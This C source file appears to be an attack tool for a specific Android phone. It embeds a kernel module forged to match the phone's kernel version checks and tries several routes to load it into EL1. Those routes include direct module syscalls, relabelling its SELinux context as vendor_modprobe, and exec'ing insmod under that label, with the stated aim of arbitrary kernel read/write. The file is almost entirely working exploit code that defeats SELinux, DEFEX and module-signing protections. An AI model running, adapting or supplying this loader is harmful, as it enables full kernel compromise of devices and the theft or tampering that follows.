/*
 * pa1q EL1 loader.
 *
 * Embeds pa1q_el1.ko, built against android15-6.6 for this phone:
 *   - vermagic suffix matches the running kernel,
 *   - __versions carries the exact CRCs extracted from the phone's vmlinux,
 *   - ctor/this_module size and offsets match the phone's struct module BTF.
 *
 *   load succeeds  -> our init ran in EL1 and read/wrote kernel memory.
 *   EPERM          -> environmental refusal (DEFEX / SELinux / caps).
 *   ENOEXEC        -> image/vermagic rejected (should not happen).
 *   EKEYREJECTED   -> signature enforced (should not happen).
 *
 * The module prints its proof to dmesg, then this loader rmmods it.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <poll.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

#include "ko_img.h"

#ifndef KO_PATH
#define KO_PATH "/data/local/tmp/pa1q_el1.ko"
#endif
#define MOD_NAME "pa1q_el1"

static const char *ctx_vendor = "u:r:vendor_modprobe:s0";

static void say(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int read_file(const char *path, char *buf, size_t n) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t r = 0;
    if (fd < 0) return -1;
    while ((size_t)r < n - 1) {
        ssize_t step = read(fd, buf + r, n - 1 - (size_t)r);
        if (step < 0 && errno == EINTR) continue;
        if (step < 0) { close(fd); return -1; }
        if (step == 0) break;
        r += step;
    }
    close(fd);
    buf[r] = 0;
    while (r > 0 && (buf[r - 1] == '\n' || buf[r - 1] == '\r')) buf[--r] = 0;
    return (int)r;
}

static int write_file(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    size_t len = strlen(s), done = 0;
    if (fd < 0) return -1;
    while (done < len) {
        ssize_t w = write(fd, s + done, len - done);
        if (w < 0 && errno == EINTR) continue;
        if (w <= 0) {
            int error = w == 0 ? EIO : (errno ? errno : EIO);
            close(fd);
            errno = error;
            return -1;
        }
        done += (size_t)w;
    }
    if (close(fd) != 0) {
        int error = errno ? errno : EIO;
        errno = error;
        return -1;
    }
    return 0;
}

static int module_loaded(void) {
    struct stat st;
    return stat("/sys/module/" MOD_NAME, &st) == 0;
}

static const char *errname(int e) {
    switch (e) {
    case 0: return "OK";
    case EPERM: return "EPERM (permission / DEFEX / SELinux / caps)";
    case EACCES: return "EACCES (permission)";
    case ENOEXEC: return "ENOEXEC (bad image / vermagic)";
    case EKEYREJECTED: return "EKEYREJECTED (signature)";
    case EEXIST: return "EEXIST (already loaded)";
    case EINVAL: return "EINVAL";
    case EBADF: return "EBADF";
    case ENOMEM: return "ENOMEM";
    case ENOENT: return "ENOENT";
    case EIO: return "EIO (insmod child failed; its own error is above)";
    case ENOSYS: return "ENOSYS (no syscall support)";
    case EOPNOTSUPP: return "EOPNOTSUPP";
    default: return "other";
    }
}

/* Does the line segment [s, s+len) mention a module-load keyword? */
static int line_has(const char *s, size_t len, const char *word) {
    size_t wlen = strlen(word);
    size_t i;

    if (wlen > len) return 0;
    for (i = 0; i + wlen <= len; i++) {
        if (strncasecmp(s + i, word, wlen) == 0) return 1;
    }
    return 0;
}

static int line_matches(const char *s, size_t len) {
    static const char *const words[] = {
        "module", "pa1q", "vermagic", "defex", "sig"
    };
    size_t i;

    for (i = 0; i < sizeof words / sizeof words[0]; i++) {
        if (line_has(s, len, words[i])) return 1;
    }
    return 0;
}

/* Read the kernel ring buffer and print the lines that explain a refusal.
 * The refusal was just written, so the newest matching lines are the ones
 * that matter: scanning oldest-first and stopping at 25 omitted them
 * whenever earlier boot logs already held 25 matches. Walk backwards and
 * keep the last 25. */
static void dump_klog(void) {
    static char buf[1 << 18];
    errno = 0;
    long n = syscall(SYS_syslog, 3 /* READ_ALL */, buf, sizeof(buf) - 1);
    char *cursor;
    size_t offsets[25];
    size_t lengths[25];
    int found = 0;
    int i;

    if (n <= 0) {
        say("klog: unavailable (syslog=%ld errno=%d)\n", n, errno);
        return;
    }
    buf[n] = 0;
    say("\n-- kernel log (module-related) --\n");
    cursor = buf + n;
    while (cursor > buf && found < 25) {
        char *line_end = cursor;
        char *line_start;

        if (line_end > buf && line_end[-1] == '\n') line_end--;
        line_start = line_end;
        while (line_start > buf && line_start[-1] != '\n') line_start--;
        if (line_matches(line_start, (size_t)(line_end - line_start))) {
            offsets[found] = (size_t)(line_start - buf);
            lengths[found] = (size_t)(line_end - line_start);
            found++;
        }
        if (line_start == buf) break;
        cursor = line_start;
    }
    for (i = found - 1; i >= 0; i--) {
        say("%.*s\n", (int)lengths[i], buf + offsets[i]);
    }
    if (!found) say("(no matching lines)\n");
}

static int try_finit(int fd) {
    errno = 0;
    long r = syscall(SYS_finit_module, fd, "", 0);
    return r < 0 ? errno : 0;
}

static int try_init_module(void) {
    errno = 0;
    long r = syscall(SYS_init_module, ko_img, (unsigned long)ko_img_len, "");
    return r < 0 ? errno : 0;
}

/* Change this process's SELinux label (only works while permissive). */
static int set_current(const char *ctx) {
    return write_file("/proc/self/attr/current", ctx);
}

static int wait_child(pid_t pid, int *status) {
    pid_t r;
    do {
        r = waitpid(pid, status, 0);
    } while (r < 0 && errno == EINTR);
    return r < 0 ? -1 : 0;
}

/* Child execs the system insmod with an exec transition, like DirtyFrag does. */
/* Step 4 loads KO_PATH by path in the insmod child, outside the
 * dev+ino+size pin write_ko took. Re-read and byte-compare the
 * embedded image before exec so a swapped file is refused here
 * instead of loaded. ponytail: a swap after this check still
 * races insmod's own open; the same-inode rewrite residual in
 * write_ko is the same class. */
static int ko_path_matches(void) {
    char chunk[4096];
    size_t done = 0;
    struct stat st;
    int fd = open(KO_PATH, O_RDONLY | O_CLOEXEC | O_NOFOLLOW | O_NONBLOCK);

    if (fd < 0) return 0;
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_size != (off_t)ko_img_len) {
        close(fd);
        return 0;
    }
    for (;;) {
        ssize_t r = read(fd, chunk, sizeof chunk);
        if (r < 0 && errno == EINTR) continue;
        if (r <= 0) break;
        if (done + (size_t)r > ko_img_len ||
            memcmp(chunk, ko_img + done, (size_t)r) != 0) {
            close(fd);
            return 0;
        }
        done += (size_t)r;
    }
    close(fd);
    return done == ko_img_len;
}

static void tail_append(char *tail, size_t cap, size_t *len,
                        const char *buf, size_t n) {
    if (n >= cap) {
        memcpy(tail, buf + (n - cap), cap);
        *len = cap;
        return;
    }
    if (*len + n > cap) {
        size_t drop = *len + n - cap;

        if (drop >= *len) {
            *len = 0;
        } else {
            memmove(tail, tail + drop, *len - drop);
            *len -= drop;
        }
    }
    memcpy(tail + *len, buf, n);
    *len += n;
}

static int try_exec_insmod(void) {
    int pipefd[2];
    int outpipe[2];
    int child_error = 0;
    size_t got = 0;

    /* The child's own setup/exec errno travels back over a pipe, like
       go.c's vendor fallback: exit codes would collapse ENOENT (no insmod
       shipped) and an attr failure into the same EIO as insmod running
       and failing, which the kernel's own refusal text already covers. */
    if (pipe2(pipefd, O_CLOEXEC) < 0) return errno;
    /* The child's stdout/stderr go through a second pipe the parent
       drains while the child runs: an insmod that prints more than a
       pipe buffer's worth (~64 KiB) blocked forever against the old
       wait-then-read parent (child stopped writing, parent stopped
       waiting). ponytail: only the last 8 KiB of child output is
       replayed after the reap; insmod's own refusal is one line at
       the tail, and a reader that never drains our stdout cannot be
       satisfied beyond one pipe buffer anyway. */
    if (pipe2(outpipe, O_CLOEXEC) < 0) {
        int failed = errno;

        close(pipefd[0]);
        close(pipefd[1]);
        return failed;
    }
    pid_t parent_pid = getpid();
    pid_t pid = fork();
    if (pid < 0) {
        int failed = errno;

        close(pipefd[0]);
        close(pipefd[1]);
        close(outpipe[0]);
        close(outpipe[1]);
        return failed;
    }
    if (pid == 0) {
        close(pipefd[0]);
        close(outpipe[0]);
        // PDEATHSIG: a killed/timed-out loader must not orphan this
        // child into exec'ing insmod after the abort (go.c's vendor
        // child has the same guard). getppid-vs-prefork-pid closes
        // the die-between-fork-and-prctl window.
        (void)!prctl(PR_SET_PDEATHSIG, SIGKILL);
        if (getppid() != parent_pid) {
            _exit(1);
        }
#define INSFAIL(e) do { \
        int v = (e); \
        (void)!write(pipefd[1], &v, sizeof v); \
        _exit(1); \
    } while (0)
        if (dup2(outpipe[1], STDOUT_FILENO) < 0 ||
            dup2(outpipe[1], STDERR_FILENO) < 0) {
            INSFAIL(errno);
        }
        if (outpipe[1] > STDERR_FILENO) close(outpipe[1]);
        /* attr/exec only takes effect on the next execve(). */
        if (write_file("/proc/self/attr/exec", ctx_vendor) != 0) {
            int failed = errno;

            say("    attr/exec setcon failed: %s\n", strerror(failed));
            INSFAIL(failed);
        }
        if (!ko_path_matches()) {
            say("    %s contents unreadable or differ from the embedded image\n", KO_PATH);
            INSFAIL(EIO);
        }
        char *argv[] = { "/vendor/bin/insmod", KO_PATH, NULL };
        char *envp[] = { "PATH=/system/bin:/vendor/bin", NULL };
        execve(argv[0], argv, envp);
        if (errno == ENOENT) {
            /* Some builds ship insmod only under /system/bin. */
            char *argv2[] = { "/system/bin/insmod", KO_PATH, NULL };

            execve(argv2[0], argv2, envp);
            argv[0] = argv2[0];
        }
        {
            int failed = errno;

            say("    exec %s: %s\n", argv[0], strerror(failed));
            INSFAIL(failed);
        }
    }
#undef INSFAIL
    close(pipefd[1]);
    close(outpipe[1]);
    int st = 0;
    int reaped = 0;
    char tail[8192];
    size_t tail_len = 0;
    struct pollfd fds[2] = { { pipefd[0], POLLIN, 0 }, { outpipe[0], POLLIN, 0 } };
    int open_count = 2;

    /* Drain both pipes while the child runs (see outpipe above): poll
       wakes on pipe data/EOF and on the 100 ms reap check, so a child
       that exits still ends the loop through EOF on both pipes. */
    while (open_count > 0) {
        int pr = poll(fds, 2, 100);

        if (pr < 0 && errno != EINTR) break;
        if (pr > 0) {
            int i;

            for (i = 0; i < 2; i++) {
                char buf[4096];
                ssize_t step;

                if (fds[i].fd < 0 ||
                    !(fds[i].revents & (POLLIN | POLLHUP | POLLERR))) {
                    continue;
                }
                step = read(fds[i].fd, buf, sizeof buf);
                if (step < 0 && errno == EINTR) continue;
                if (step <= 0) {
                    close(fds[i].fd);
                    fds[i].fd = -1;
                    open_count--;
                    continue;
                }
                if (i == 1) {
                    tail_append(tail, sizeof tail, &tail_len, buf,
                                (size_t)step);
                } else if (got < sizeof child_error) {
                    size_t want = sizeof child_error - got;
                    size_t take = (size_t)step < want ? (size_t)step : want;

                    memcpy((char *)&child_error + got, buf, take);
                    got += take;
                }
            }
        }
        if (!reaped) {
            pid_t w;

            do {
                w = waitpid(pid, &st, WNOHANG);
            } while (w < 0 && errno == EINTR);
            if (w == pid) reaped = 1;
        }
        if (reaped) {
            /* Best-effort final drain of what is already buffered; a
               grandchild holding the pipe open must not hang the reap. */
            while (fds[1].fd >= 0) {
                struct pollfd z = { outpipe[0], POLLIN, 0 };
                char buf[4096];
                ssize_t step;

                if (poll(&z, 1, 0) <= 0 ||
                    !(z.revents & (POLLIN | POLLHUP | POLLERR))) {
                    break;
                }
                step = read(outpipe[0], buf, sizeof buf);
                if (step <= 0) break;
                tail_append(tail, sizeof tail, &tail_len, buf,
                            (size_t)step);
            }
            break;
        }
    }
    /* pipefd[0] stays open for the errno read below; the output pipe
       is done either way. */
    if (fds[1].fd >= 0) close(fds[1].fd);
    if (tail_len > 0) {
        size_t done = 0;

        while (done < tail_len) {
            ssize_t step = write(STDOUT_FILENO, tail + done, tail_len - done);

            if (step < 0 && errno == EINTR) continue;
            if (step <= 0) break;
            done += (size_t)step;
        }
    }
    /* Positive errno out, like try_finit: errno at the caller is whatever
       the last library call left, not why this child failed. insmod prints
       its own error in the child, so a nonzero exit needs no detail. */
    if (!reaped && wait_child(pid, &st) != 0) {
        close(pipefd[0]);
        return errno ? errno : EIO;
    }
    while (got < sizeof child_error) {
        ssize_t step = read(pipefd[0], (char *)&child_error + got,
                            sizeof child_error - got);

        if (step < 0 && errno == EINTR) {
            continue;
        }
        if (step <= 0) {
            break;
        }
        got += (size_t)step;
    }
    close(pipefd[0]);
    if (got == sizeof child_error && child_error > 0) return child_error;
    if (WIFEXITED(st)) return WEXITSTATUS(st) ? EIO : 0;
    return EIO;
}

/* Writes the embedded image and returns a read-only fd for finit_module,
 * or -1. O_NOFOLLOW refuses a pre-planted symlink at KO_PATH instead of
 * truncating its target. finit_module on the still-open writer fd fails
 * ETXTBSY (kernel_read_file deny_write_access), so the writer is closed
 * and KO_PATH reopened O_RDONLY, pinned by an fstat dev+ino+size match
 * against the file just written: a path swapped for another file in
 * between is refused, not loaded. ponytail: an in-place rewrite of the
 * same loader-owned inode in the gap is not excluded. */
static int write_ko(void) {
    int fd = open(KO_PATH,
                  O_RDWR | O_CREAT | O_TRUNC | O_CLOEXEC | O_NOFOLLOW, 0644);
    struct stat before, after;
    size_t done = 0;

    if (fd < 0) {
        say("cannot create %s: %s\n", KO_PATH, strerror(errno));
        return -1;
    }
    if (fstat(fd, &before) != 0) {
        say("cannot prepare %s: %s\n", KO_PATH, strerror(errno));
        close(fd);
        return -1;
    }
    if (!S_ISREG(before.st_mode)) {
        say("cannot prepare %s: not a regular file\n", KO_PATH);
        close(fd);
        return -1;
    }
    while (done < ko_img_len) {
        ssize_t w = write(fd, ko_img + done, ko_img_len - done);
        if (w < 0 && errno == EINTR) continue;
        if (w <= 0) {
            int error = w == 0 ? EIO : (errno ? errno : EIO);
            say("short write to %s (%s)\n", KO_PATH, strerror(error));
            close(fd);
            return -1;
        }
        done += (size_t)w;
    }
    if (fchmod(fd, 0644) != 0 || fstat(fd, &before) != 0) {
        say("cannot prepare %s: %s\n", KO_PATH, strerror(errno));
        close(fd);
        return -1;
    }
    if (close(fd) != 0) {
        say("cannot prepare %s: %s\n", KO_PATH, strerror(errno));
        return -1;
    }
    fd = open(KO_PATH, O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
    {
        // A dev+ino+size mismatch has no errno of its own: preset EIO
        // (like go.c's ko_read_fd) instead of printing whatever the
        // last library call left in errno.
        int error = EIO;
        if (fd < 0) {
            error = errno;
        } else if (fstat(fd, &after) != 0) {
            error = errno;
        } else if (after.st_dev != before.st_dev ||
                   after.st_ino != before.st_ino ||
                   after.st_size != (off_t)ko_img_len) {
            error = EIO;
        } else {
            return fd;
        }
        say("cannot reopen %s read-only as written: %s\n",
            KO_PATH, strerror(error));
        if (fd >= 0) close(fd);
        return -1;
    }
}

int main(void) {
    struct utsname u;
    char tmp[256];

    setvbuf(stdout, NULL, _IONBF, 0);
    say("=== pa1q module-load probe ===\n");

    if (uname(&u) == 0)
        say("uname: %s %s %s\n", u.sysname, u.release, u.machine);
    say("uid=%d euid=%d\n", getuid(), geteuid());

    if (read_file("/proc/self/attr/current", tmp, sizeof tmp) >= 0)
        say("selinux ctx: %s\n", tmp);
    if (read_file("/sys/fs/selinux/enforce", tmp, sizeof tmp) >= 0)
        say("selinux enforce: %s\n", tmp);
    if (read_file("/proc/sys/kernel/modules_disabled", tmp, sizeof tmp) >= 0)
        say("modules_disabled: %s\n", tmp);

    int pre = module_loaded();
    say("module %s already loaded: %s\n", MOD_NAME, pre ? "yes" : "no");
    if (pre) {
        say("\nRESULT: module loading already works on this boot "
            "(an LKM is live).\n");
        say("No need to probe further; leaving it alone.\n");
        return 0;
    }

    /* fd < 0 (write_ko failed): the file-based rungs (1, 3, 4) are
     * gated off, but init_module from memory still runs, like
     * go.c's load_module. */
    int fd = write_ko();

    int rc = 0;
    int first_err = 0;
    const char *how = NULL;

    if (fd >= 0) {
        say("\n[1] finit_module(fd) from current context\n");
        rc = try_finit(fd);
        if (rc && !first_err) first_err = rc;
        say("    -> %d %s\n", rc, errname(rc));
        if (!rc) how = "finit_module, current context";
    }

    if (fd < 0 || rc) {
        say("[2] init_module(image) from current context\n");
        rc = try_init_module();
        if (rc && !first_err) first_err = rc;
        say("    -> %d %s\n", rc, errname(rc));
        if (!rc) how = "init_module, current context";
    }

    if (rc && fd >= 0) {
        say("[3] setcon(%s) then finit_module\n", ctx_vendor);
        pid_t parent_pid = getpid();
        pid_t pid = fork();
        if (pid == 0) {
            (void)!prctl(PR_SET_PDEATHSIG, SIGKILL);
            if (getppid() != parent_pid) {
                _exit(1);
            }
            if (set_current(ctx_vendor) != 0) {
                say("    setcon failed: %s\n", strerror(errno));
                _exit(2);
            }
            int e = try_finit(fd);
            say("    -> %d %s\n", e, errname(e));
            _exit(e ? 1 : 0);
        }
        int st = 0;
        if (pid < 0) {
            say("    fork failed: %s\n", strerror(errno));
            rc = EPERM;
            if (!first_err) first_err = EPERM;
        } else if (wait_child(pid, &st) == 0 && WIFEXITED(st) && WEXITSTATUS(st) == 0) {
            rc = 0;
            how = "finit_module as vendor_modprobe";
        } else {
            if (WIFSIGNALED(st))
                say("    vendor finit child killed by signal %d\n",
                    WTERMSIG(st));
            rc = EPERM;
            if (!first_err) first_err = EPERM;
        }
    }

    if (rc && fd >= 0) {
        say("[4] exec insmod with exec transition\n");
        int e = try_exec_insmod();
        if (module_loaded()) {
            rc = 0;
            how = "insmod as vendor_modprobe";
            if (e)
                say("    -> %d %s (module loaded anyway)\n", e, errname(e));
        } else {
            say("    -> failed (%s)\n", errname(e));
            rc = EPERM;
            if (!first_err) first_err = EPERM;
        }
    }

    if (fd >= 0)
        close(fd);

    int loaded = module_loaded();
    if (!rc && loaded) {
        say("\nloaded as /sys/module/%s\n", MOD_NAME);
        say("unloading again...\n");
        errno = 0;
        long d = syscall(SYS_delete_module, MOD_NAME, O_NONBLOCK);
        say("    delete_module -> %ld %s\n", d, d < 0 ? strerror(errno) : "OK");
        if (module_loaded())
            say("    WARNING: still loaded; reboot clears it\n");
    } else if (!rc && !loaded) {
        say("\nsyscall returned success but no /sys/module/%s "
            "(unexpected)\n", MOD_NAME);
    }

    dump_klog();

    say("\n=== verdict ===\n");
    if (!rc && loaded)
        say("MODULE INJECTION WORKS (%s)\n"
            "The module's init ran in EL1. A loaded module can call\n"
            "kallsyms_lookup_name and read/write any kernel address, so the\n"
            "injector is a module -- no arbitrary-R/W exploit needed.\n",
            how ? how : "unknown path");
    else
        say("MODULE INJECTION BLOCKED before init: %s\n"
            "The image matches this kernel exactly (vermagic suffix, per-symbol\n"
            "CRCs from its vmlinux, struct module layout identical to its BTF),\n"
            "so a refusal is environmental: exec context, file label/DEFEX, or\n"
            "missing CAP_SYS_MODULE.\n",
            errname(first_err ? first_err : EPERM));
    /* A caller checking $? must see the verdict, not unconditional success. */
    return (!rc && loaded) ? 0 : 1;
}
